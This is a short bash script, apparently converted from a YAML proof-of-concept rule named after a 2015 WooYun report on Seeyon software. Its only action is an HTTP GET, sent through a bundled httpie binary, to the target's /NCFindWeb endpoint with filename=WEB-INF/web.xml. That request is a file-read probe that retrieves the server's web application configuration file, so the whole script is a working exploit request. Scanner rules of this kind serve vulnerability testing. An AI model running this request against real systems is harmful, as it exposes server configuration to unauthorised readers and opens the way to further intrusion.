#!/bin/bash
# Converted from pocs\seeyon-wooyun-2015-148227.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/NCFindWeb?service=IPreAlertConfigService&filename=WEB-INF/web.xml"
